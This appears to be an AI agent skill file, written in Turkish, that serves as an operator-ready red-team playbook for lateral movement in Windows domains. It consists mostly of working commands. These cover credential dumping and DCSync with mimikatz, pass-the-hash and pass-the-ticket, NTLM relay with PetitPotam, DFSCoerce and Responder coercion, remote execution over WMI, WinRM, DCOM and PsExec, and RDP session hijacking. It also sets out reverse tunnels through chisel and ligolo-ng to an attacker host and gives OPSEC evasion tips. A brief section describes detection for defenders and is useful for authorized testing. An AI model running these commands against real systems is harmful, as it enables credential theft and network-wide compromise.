---
name: offensive-lateral-movement
description: "Yetkilendirilmiş red team tatbikatları için kapsamlı yanal hareket (lateral movement) tradecraft; kimlik bilgisi tabanlı hareket (pass-the-hash, pass-the-ticket, overpass-the-hash), NTLM relay saldırıları (PetitPotam, DFSCoerce, PrinterBug zorlamasıyla ntlmrelayx), uzaktan yürütme protokolleri (WMI, WinRM, DCOM, PsExec ve alternatifleri), RDP oturum ele geçirme ve tünel araçlarıyla (chisel, ligolo-ng, SSH tünelleri, SOCKS proxy'leri) ağ pivoting'i kapsamı. Mimikatz, crackmapexec/netexec, impacket paketi ve evil-winrm için operatöre hazır komut dizileri; OPSEC değerlendirmeleri, SMB signing bypass ve tespit kaçınması vurgusuyla. MITRE ATT&CK T1021 (Remote Services), T1550 (Use Alternate Authentication Material) ve alt-teknilere eşlenir. Blue team farkındalığı için savunmacı perspektifli tespit rehberliği ve iç sızma testleri ile assumed-breach egzersizlerinde karşılaşılan yaygın yanal hareket senaryoları için hızlı bir tatbikat cheat sheet'i içerir."
---

# Saldırı Odaklı Yanal Hareket

Yanal hareket, ilk ele geçirme (compromise) sonrası ağ genelinde erişiminizi genişlettiğiniz fazdır. Hasat ettiğiniz kimlik bilgilerini, token manipülasyonunu veya protokol istismarını kullanarak bir sistemden diğerine geçersiniz. Amaç, tespit izini minimize ederek yüksek değerli hedeflere -- domain controller'lara, veritabanı sunucularına, dosya paylaşımlarına -- ulaşmaktır. Buradaki her teknik, güncel ana bilgisayarda en az bir geçerli kimlik bilgisi veya oturum token'ına sahip olduğunuzu varsayar.

Bu skill, kimlik bilgisi tabanlı hareketi, NTLM relay'i, uzaktan yürütme protokollerini, oturum ele geçirmeyi (session hijacking) ve ağ tünellemesini kapsar. Bunları yalnızca yetkilendirilmiş tatbikatlarda uygulayın.

## Hızlı Akış

1. Erişilebilir host'ları ve açık portları numaralandırın (445, 5985, 5986, 3389, 22, 135).
2. Güncel host'tan kimlik bilgilerini hasat edin (LSASS, SAM, cached creds).
3. Keşfettiğiniz host'lar genelinde kimlik bilgisi yeniden kullanımını crackmapexec/netexec ile test edin.
4. Mevcut kimlik bilgilerine ve hedef servislere uygun bir hareket tekniği seçin.
5. Daha ileri gitmeden yeni host'ta kalıcılığı (persistence) kurun.
6. Segmentli ağlara ulaşmanız gerekiyorsa tünel kurulumu yapın.
7. Tatbikat raporunuz için her pivot'u belgeleyin.

---

## Pass-the-Hash

Pass-the-hash (PtH), düz metin parolayı bilmeden bir NTLM hash'i ile kimlik doğrulamanızı sağlar. Hash'leri LSASS'tan, SAM veritabanından veya NTDS.dit'ten çıkarıp kimlik doğrulama isteklerine enjekte edersiniz.

Güncel host'ta mimikatz ile hash çıkarın:

```powershell
# Elevate to debug privilege and dump logon passwords
privilege::debug
sekurlsa::logonpasswords

# Dump SAM hashes (requires SYSTEM)
lsadump::sam

# Dump domain hashes from ntds.dit (on a DC)
lsadump::dcsync /domain:corp.local /all /csv
```

Hash'i ağ genelinde denemek (spray) için crackmapexec (veya netexec) kullanın:

```bash
# Test a single hash against a subnet
crackmapexec smb 10.10.10.0/24 -u administrator -H aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0

# Execute a command on a target via PtH
crackmapexec smb 10.10.10.50 -u admin -H <NT_HASH> -x "whoami /all"

# netexec (modern fork) with same syntax
nxc smb 10.10.10.0/24 -u admin -H <NT_HASH> --shares
```

Shell erişimi için impacket kullanın:

```bash
# PtH with psexec
impacket-psexec -hashes aad3b435b51404ee:<NT_HASH> corp.local/administrator@10.10.10.50

# PtH with wmiexec (stealthier, no service creation)
impacket-wmiexec -hashes aad3b435b51404ee:<NT_HASH> corp.local/administrator@10.10.10.50

# PtH with evil-winrm
evil-winrm -i 10.10.10.50 -u administrator -H <NT_HASH>
```

OPSEC notu: PsExec hedefte bir servis oluşturur (event 7045). Mümkün olduğunda wmiexec veya evil-winrm'i tercih edin. Birden çok hash'e karşı birden çok kullanıcıyı test ederken kilitlenmeleri önlemek için crackmapexec'i `--no-bruteforce` ile kullanın.

---

## Pass-the-Ticket ve Overpass-the-Hash

Pass-the-ticket (PtT), çalınmış bir Kerberos TGT veya TGS'yi oturumunuza enjekte eder; ticket sahibi olarak kimlik doğrulamanızı sağlar. Overpass-the-hash ise bir NTLM hash'ini Kerberos ticket'ına çevirir; yalnızca bu hash ile Kerberos tabanlı erişim kazanırsınız.

Bellekteki ticket'ları mimikatz ile dışa aktarın:

```powershell
# List all Kerberos tickets in memory
sekurlsa::tickets /export

# Inject a stolen TGT into the current session
kerberos::ptt C:\tickets\admin_krbtgt.kirbi
```

Overpass-the-hash -- bir NTLM hash'i ile Kerberos TGT isteyin:

```powershell
# Overpass-the-hash: create a new logon session with the hash
sekurlsa::pth /user:administrator /domain:corp.local /ntlm:<NT_HASH> /run:powershell.exe
```

Linux'ta impacket kullanarak:

```bash
# Request a TGT with a hash (overpass-the-hash)
impacket-getTGT -hashes aad3b435b51404ee:<NT_HASH> corp.local/administrator

# Set the ticket in the environment
export KRB5CCNAME=administrator.ccache

# Use the ticket with psexec
impacket-psexec -k -no-pass corp.local/administrator@dc01.corp.local
```

Belirli bir SPN için servis ticket'ı isteyin:

```bash
# Get a TGS for CIFS service on a target
impacket-getST -spn cifs/fileserver.corp.local -hashes aad3b435b51404ee:<NT_HASH> corp.local/administrator
```

OPSEC notu: Kerberos kimlik doğrulaması 4768 (TGT isteği) ve 4769 (TGS isteği) event'lerini üretir. Overpass-the-hash, domain varsayılanı AES olduğu halde RC4 şifrelemeli anormal bir 4768 üretir -- bu bilinen bir tespit sinyalidir.

---

## NTLM Relay Saldırıları

NTLM relay, kimlik doğrulama denemelerini yakalar ve bir hedef servise yönlendirir. Bir makineyi kendi listener'ınıza kimlik doğrulamaya zorluyorsunuz (coerce), sonra o kimlik doğrulamasını SMB signing'in zorlanmadığı başka bir host'a relay ediyorsunuz.

Ağ genelinde SMB signing'i kontrol edin:

```bash
# Identify hosts without SMB signing required
crackmapexec smb 10.10.10.0/24 --gen-relay-list relay_targets.txt

# Alternative with nmap
nmap --script smb2-security-mode -p 445 10.10.10.0/24
```

Yakalanan kimlik doğrulamayı relay etmek için ntlmrelayx'i kurun:

```bash
# Relay to targets without SMB signing, dump SAM
impacket-ntlmrelayx -tf relay_targets.txt -smb2support

# Relay and execute a command
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -c "whoami > C:\\relay_proof.txt"

# Relay to LDAP for delegation abuse or shadow credentials
impacket-ntlmrelayx -t ldaps://dc01.corp.local --shadow-credentials --shadow-target ws01$

# Relay to ADCS web enrollment for certificate theft
impacket-ntlmrelayx -t http://ca.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```

PetitPotam ile (MS-EFSR istismarı) kimlik doğrulamaya zorlayın:

```bash
# Unauthenticated coercion (patched but often still works)
python3 PetitPotam.py <LISTENER_IP> <TARGET_DC_IP>

# Authenticated coercion
python3 PetitPotam.py -u user -p password -d corp.local <LISTENER_IP> <TARGET_DC_IP>
```

DFSCoerce ile (MS-DFSNM) zorlayın:

```bash
python3 dfscoerce.py -u user -p password -d corp.local <LISTENER_IP> <TARGET_DC_IP>
```

PrinterBug ile (MS-RPRN) zorlayın:

```bash
python3 printerbug.py corp.local/user:password@<TARGET_DC_IP> <LISTENER_IP>
```

Zehirleme (poisoning) ve yakalama için Responder'ı kurun:

```bash
# Poison LLMNR/NBT-NS and capture hashes
responder -I eth0 -wFb

# Run in analysis mode first to identify traffic
responder -I eth0 -A
```

OPSEC notu: NTLM relay gürültülüdür. Responder zehirlemesi, yinelenen isim çözümleme yanıtlarının izlenmesiyle tespit edilebilir. PetitPotam zorlaması, DC'den listener'ınıza event 4624 type 3 logonlar üretir.

---

## Uzaktan Yürütme Yöntemleri

Geçerli kimlik bilginiz olduğunda birden çok protokol uzaktan komut yürütmenize izin verir. Her biri farklı bir adli iz bırakır.

### WMI Yürütme

```bash
# impacket wmiexec -- semi-interactive shell via WMI
impacket-wmiexec corp.local/admin:Password1@10.10.10.50

# Execute a single command
impacket-wmiexec corp.local/admin:Password1@10.10.10.50 "ipconfig /all"

# With hash
impacket-wmiexec -hashes :<NT_HASH> corp.local/admin@10.10.10.50
```

WMI bir servis oluşturmaz. Çıktı, ADMIN$ paylaşımında geçici bir dosyaya yazılır ve okunur. WMI event log'ları üretir (Microsoft-Windows-WMI-Activity).

### WinRM / PSRemoting

```bash
# evil-winrm interactive shell
evil-winrm -i 10.10.10.50 -u admin -p 'Password1'

# With hash
evil-winrm -i 10.10.10.50 -u admin -H <NT_HASH>

# Upload/download files
upload /local/path/payload.exe C:\Windows\Temp\payload.exe
download C:\Users\admin\Desktop\flag.txt /local/loot/flag.txt
```

```powershell
# Native PowerShell remoting
$cred = Get-Credential
Enter-PSSession -ComputerName 10.10.10.50 -Credential $cred
Invoke-Command -ComputerName 10.10.10.50 -Credential $cred -ScriptBlock { whoami }
```

WinRM, 5985 (HTTP) veya 5986 (HTTPS) portunun açık olmasını ve kullanıcının Remote Management Users grubunda (veya local admin) olmasını gerektirir.

### PsExec ve Alternatifleri

```bash
# impacket psexec -- creates a service, uploads binary
impacket-psexec corp.local/admin:Password1@10.10.10.50

# smbexec -- no binary upload, uses cmd.exe service
impacket-smbexec corp.local/admin:Password1@10.10.10.50

# atexec -- scheduled task execution
impacket-atexec corp.local/admin:Password1@10.10.10.50 "whoami"

# dcomexec -- DCOM MMC20.Application or ShellWindows
impacket-dcomexec -object MMC20 corp.local/admin:Password1@10.10.10.50
```

### DCOM Yanal Hareketi

```powershell
# Instantiate MMC20.Application on remote host
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","10.10.10.50"))
$com.Document.ActiveView.ExecuteShellCommand("cmd.exe",$null,"/c whoami > C:\dcom_proof.txt","7")

# ShellWindows method
$com = [activator]::CreateInstance([type]::GetTypeFromCLSID("9BA05972-F6A8-11CF-A442-00A0C90A8F39","10.10.10.50"))
$com.item().Document.Application.ShellExecute("cmd.exe","/c calc.exe","C:\Windows\System32",$null,0)
```

DCOM, 135 portu ve dinamik RPC portlarını gerektirir. DCOM event log'ları üretir (DistributedCOM 10016 hataları yaygın uçgörülerdir).

---

## RDP Oturum Ele Geçirme

Bir terminal sunucusunda SYSTEM yetkiniz varsa, disconnected RDP oturumlarını oturum sahibinin parolasını bilmeden ele geçirebilirsiniz.

```powershell
# List active sessions
query user

# Hijack a disconnected session (requires SYSTEM context)
# Session ID 2, redirect to your console session
tscon 2 /dest:console

# Create a service to run tscon as SYSTEM
sc create sesshijack binpath= "cmd.exe /k tscon 2 /dest:console"
net start sesshijack
```

Bu teknik (T1563.002), yöneticilerin oturumlarını disconnected bıraktığı jump server'lar üzerinde güçlüdür. Event 4778 (oturum yeniden bağlandı) ve 4779 (oturum kesildi) üretir.

---

## SSH Pivoting ve Tünelleme

Bir Linux host'una veya OpenSSH kurulu bir Windows host'una sızdığınızda, aksi takdirde erişilemez ağ segmentlerine ulaşmak için tünel kurarsınız.

### SSH Tünelleri

```bash
# Local port forward: access 10.10.20.50:445 through pivot host
ssh -L 8445:10.10.20.50:445 user@pivot-host

# Dynamic SOCKS proxy through pivot host
ssh -D 1080 user@pivot-host

# Use proxychains with the SOCKS proxy
proxychains crackmapexec smb 10.10.20.0/24

# Remote port forward: expose internal service to your attack box
ssh -R 8080:127.0.0.1:80 user@attack-box
```

### Chisel

```bash
# On your attack box (server mode)
chisel server --reverse --port 8080

# On the pivot host (client, reverse SOCKS)
chisel client <ATTACK_IP>:8080 R:socks

# This creates a SOCKS5 proxy on attack box port 1080
# Use with proxychains
proxychains impacket-psexec corp.local/admin:Password1@10.10.20.50
```

### Ligolo-ng

```bash
# On attack box: start the proxy
ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# On pivot host: connect the agent
ligolo-agent -connect <ATTACK_IP>:11601 -ignore-cert

# In the ligolo interface, add a route to the target network
>> session
>> ifconfig
>> start
# On attack box, add route
sudo ip route add 10.10.20.0/24 dev ligolo
```

Ligolo-ng, attack box'ınızda bir TUN arayüzü oluşturur ve proxychains'e ihtiyaç duymadan hedef ağa doğrudan IP katmanı erişimi sağlar. Proxy yapılandırması desteklemeyen araçlar için SOCKS proxy'lemeye göre belirgin biçimde daha güvenilirdir.

### Çift Pivot (Double Pivots)

```bash
# Chain two SSH tunnels for multi-hop pivoting
# Hop 1: pivot1 can reach pivot2
ssh -L 2222:pivot2:22 user@pivot1

# Hop 2: through pivot2 to the final target network
ssh -L 8445:10.10.30.50:445 -p 2222 user@127.0.0.1

# Chisel double pivot
# Attack -> pivot1 -> pivot2 -> target
# On pivot1: chisel server + client chained
chisel server --port 9001 --reverse
chisel client <ATTACK_IP>:8080 R:socks
# On pivot2: connect through pivot1
chisel client pivot1:9001 R:1081:socks
```

---

## Tespit / Savunmacı Bakış Açısı

Savunmacıların nelere baktığını anlayın; böylece tespit riskini verebilirsiniz.

| Teknik      | Birincil Tespit                       | Event ID'ler / Loglar                |
|-------------|----------------------------------------|--------------------------------------|
| Pass-the-Hash | Önünde type 10 olmayan type 3 NTLM logon | 4624 (logon type 3, 9)           |
| Pass-the-Ticket | AES varsayılanken RC4 ile TGT isteği | 4768, 4769                         |
| NTLM Relay  | Makine hesabının olağandışı servislere kimlik doğrulaması | 4624, NTLM audit logları |
| PsExec      | Servis oluşturma, ADMIN$ paylaşım erişimi | 7045, 5145                       |
| WMI         | WMI süreç oluşturma, ADMIN$ üzerinde geçici dosya | WMI-Activity, 4688        |
| WinRM       | WSMan bağlantısı, PowerShell remoting logları | Microsoft-Windows-WinRM      |
| DCOM        | DistributedCOM hataları, RPC trafiği  | 10016, 4688                          |
| RDP Hijack  | Logon olmadan oturum yeniden bağlanması | 4778, 4779                         |
| Chisel/Ligolo | Olağandışı giden bağlantılar, TUN arayüzü | Netflow, Sysmon 3                |

Karşılaşacağınız temel savunmacı kontrolleri:
- **SMB signing enforcement**, relay saldırılarını tamamen engeller.
- **Credential Guard**, modern Windows'ta LSASS hash çıkarımını önler.
- **Windows Defender Credential Guard**, Kerberos ticket'larını bellekte korur.
- **LAPS**, local admin hash'lerini host başına benzersiz yapar ve PtH kapsamını daraltır.
- **Tiered administration**, yetkili hesapların nerede logon olabileceğini kısıtlar.
- **Ağ segmentasyonu**, yanal erişim menzilini sınırlar.
- **Sysmon**, doğru yapılandırılsa buradaki tekniklerin çoğunu ortaya çıkaran süreç oluşturma, ağ bağlantısı ve named pipe event'lerini yakalar.

---

## Tatbikat Cheat Sheet'i

Yaygın yanal hareket senaryoları için hızlı referans:

```text
SCENARIO                          TECHNIQUE                    TOOL / COMMAND
-------------------------------   --------------------------   ----------------------------------------
Have NTLM hash, SMB open          Pass-the-Hash                crackmapexec smb -H / impacket-wmiexec -hashes
Have NTLM hash, WinRM open        PtH over WinRM               evil-winrm -H
Have cleartext creds               PSRemoting / WinRM           evil-winrm -u -p / Enter-PSSession
Have Kerberos ticket               Pass-the-Ticket              export KRB5CCNAME= / kerberos::ptt
No creds, SMB signing off          NTLM Relay                   ntlmrelayx + PetitPotam/Responder
SYSTEM on terminal server          RDP Hijack                   tscon <ID> /dest:console
Need to reach segmented net        Tunneling                    chisel / ligolo-ng / ssh -D
Linux pivot host                   SSH tunneling                ssh -D 1080 / ssh -L
Need full IP-layer access          Ligolo-ng                    ligolo-proxy + ligolo-agent
Multi-hop pivot                    Chained tunnels              SSH ProxyJump / chisel chain
Domain creds, want Kerberos        Overpass-the-Hash            sekurlsa::pth / impacket-getTGT
Need stealth execution             WMI / DCOM                   impacket-wmiexec / dcomexec
```

MITRE ATT&CK referansları:
- T1021 -- Remote Services (.001 RDP, .002 SMB, .003 DCOM, .004 SSH, .006 WinRM)
- T1550 -- Use Alternate Authentication Material (.002 PtH, .003 PtT)
- T1557 -- Adversary-in-the-Middle (.001 LLMNR/NBT-NS Poisoning)
- T1563 -- Remote Service Session Hijacking (.002 RDP Hijacking)

---

## Temel Kaynaklar

- Mimikatz wiki: https://github.com/gentilkiwi/mimikatz/wiki
- Impacket examples: https://github.com/fortra/impacket/tree/master/examples
- CrackMapExec / NetExec documentation: https://www.netexec.wiki/
- Evil-WinRM: https://github.com/Hackplayers/evil-winrm
- Chisel: https://github.com/jpillora/chisel
- Ligolo-ng: https://github.com/nicocha30/ligolo-ng
- PetitPotam: https://github.com/topotam/PetitPotam
- DFSCoerce: https://github.com/Wh04m1001/DFSCoerce
- The Hacker Recipes -- NTLM relay: https://www.thehacker.recipes/ad/movement/ntlm/relay
- MITRE ATT&CK Lateral Movement: https://attack.mitre.org/tactics/TA0008/
